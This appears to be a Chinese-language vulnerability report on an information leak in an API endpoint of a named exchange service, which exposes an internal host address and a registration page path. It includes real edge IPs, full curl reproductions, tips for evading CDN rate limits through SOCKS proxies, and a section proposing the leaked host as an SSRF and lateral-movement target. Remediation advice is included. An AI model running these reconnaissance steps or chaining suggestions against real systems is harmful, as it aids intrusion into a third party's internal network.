# Aivora customer-svc POST /customer/api/user/user_center_info 登录用户回显内网主机与注册页路径

## 结论
`customer-svc` 的 `POST /customer/api/user/user_center_info` 需要登录，但返回体里的 `data.inviteUrl`
把邀请链接的 host 直接写成内网节点地址（本例 `https://172.17.38.232/register_phone.html?inviteCode=...`）。
任何普通登录用户都能拿到 `172.17.0.0/16` 内网中一台真实在跑、承载注册页的 web 节点及其业务路径。

属**信息泄露（low）**：只泄露内网拓扑与该用户自身的打码账号信息，不含他人数据或凭据；端点本身无
SSRF/注入/IDOR 原语。价值在于把另一条匿名节点池泄露（`/spot/api/limit_ip_login`，随机下发容器 IP）
升级为「稳定主机 + 具体业务路径」，为后续 SSRF / 内网横向提供精确目标。

## 入口
- 对外：`https://ws.aivora.com/customer/api/user/user_center_info`
- 上游：`api.aivora.com` 的同路径（经 `X-Forwarded-Host: api.aivora.com` 选择）
- 边缘可达 IP：`104.166.162.40 / .42 / .183`
- 必带载体头：`Host: ws.aivora.com` + `X-Forwarded-Host: api.aivora.com`
  + `platform: ANDROID` + `exchange-client: app` + `x-app-version: 5.6.5`

## 前置条件
- 一个自控可登录账号对应的 `exchange-token`（64 hex）。
- socks 出口（直连常被 CDN 以 429 拦）；本机有 TUN/fake-IP/全局代理时必须 `--resolve` 钉边缘真实 IP。
- 请求体 `{}`，`Content-Type: application/json`。

## 第 1 枪：无票基线（确认 handler 存在且需登录）
```http
POST /customer/api/user/user_center_info HTTP/1.1
Host: ws.aivora.com
X-Forwarded-Host: api.aivora.com
platform: ANDROID
exchange-client: app
x-app-version: 5.6.5
Content-Type: application/json

{}
```
```bash
curl.exe -sS -k --noproxy '*' -x socks4a://<SOCKS_EXIT>:4145 \
  --resolve ws.aivora.com:443:<EDGE_IP> \
  -H 'Host: ws.aivora.com' \
  -H 'X-Forwarded-Host: api.aivora.com' \
  -H 'platform: ANDROID' \
  -H 'exchange-client: app' \
  -H 'x-app-version: 5.6.5' \
  -H 'Content-Type: application/json' \
  --data '{}' \
  https://ws.aivora.com/customer/api/user/user_center_info
```
期望：HTTP 200 / 78B
```json
{"code":"10002", ...}
```
（user not login —— 证明该 handler 存在且走登录门）

## 第 2 枪：带自控票（核心）
同第 1 枪，仅追加：
```http
exchange-token: <64hex 自控票>
```
```bash
curl.exe -sS -k --noproxy '*' -x socks4a://<SOCKS_EXIT>:4145 \
  --resolve ws.aivora.com:443:<EDGE_IP> \
  -H 'Host: ws.aivora.com' \
  -H 'X-Forwarded-Host: api.aivora.com' \
  -H 'platform: ANDROID' \
  -H 'exchange-client: app' \
  -H 'x-app-version: 5.6.5' \
  -H 'exchange-token: <64hex 自控票>' \
  -H 'Content-Type: application/json' \
  --data '{}' \
  https://ws.aivora.com/customer/api/user/user_center_info
```
期望：HTTP 200 / 382B
```json
{"code":"0","msg":"Succeed","data":{
  "mobileNumber":"<REDACTED>",
  "nickName":"User986047",
  "feeCoinRate":"40.00","useFeeCoinOpen":0,"fee_coin_open":"0",
  "accountStatus":0,"feeCoin":"TOKEN",
  "inviteUrl":"https://172.17.38.232/register_phone.html?inviteCode=<INVITE_CODE>",
  "inviteCode":"<INVITE_CODE>",
  "roleName":"","id":10041177,"notPassReason":"","authLevel":3
},"message":null,"succ":true}
```

## 判据
1. 无票 → 200 / 78B / `code=10002`；带票 → 200 / `code=0`，回显 `data` 对象。两态差分确认需登录。
2. `data.inviteUrl` 的 host 是 RFC1918 `172.17.x.x`（Docker 默认 bridge 网段），不是公网域名。
3. `inviteUrl` 带具体业务路径 `register_phone.html` ⇒ 泄露的是「稳定内网 web 节点 + 业务入口」，
   比另一条 `/spot/api/limit_ip_login` 随机下发的容器 IP 池更具指向性。
4. 多账号 / 多次调用该 host 保持稳定（本例恒 `172.17.38.232`）→ 稳定节点；若漂移则按节点池记。

## 常见失败原因
- 漏 `X-Forwarded-Host: api.aivora.com` → 落别的 vhost 或全局兜底信封（118B / `code=10001`）。
- 本机 fake-IP/TUN 劫持 SNI → 必须 `--resolve` 钉边缘真实 IP，否则拿到 CDN 假响应。
- 用无票请求测 → 恒 `10002`，误判端点不存在。
- 出口被 CDN 429 → 换 socks 出口并降频（≥3.5s/枪）。
- token 过期 / 来自其他 app 版本 → 仍 `10002`，换新票。

## 边界与后续用法
- 本端点只读自身账号信息，`{}` 空体；未观察到参数注入面，不要往 IDOR 方向硬猜。
- 泄露地址可作 SSRF / 代理原语的目标候选：`https://172.17.38.232/register_phone.html`（80/443 口径待验证）。
- 与 `/spot/api/limit_ip_login`（匿名随机下发 `172.17.x` 容器地址池）交叉使用：先拿地址池，再用本端点
  把「随机 IP」收敛成「稳定主机 + 注册页路径」。

## 修复建议
1. `inviteUrl` 应使用面向客户端的公网域名，不要把内网节点地址下发给客户端。
2. 邀请链接生成逻辑与内网拓扑解耦（由服务端在公网入口侧改写）。
3. 返回体做字段最小化，`mobileNumber` 等 PII 按需打码（当前已是打码态）。

## 价值定位
纯信息泄露（low），不直接产生 WebShell / 会话 / 隧道。但它是内网测绘的高置信信号：
登录用户即可稳定取得一台内网 web 节点及其业务路径，配合既有节点池泄露可显著提高 SSRF/横向的命中率。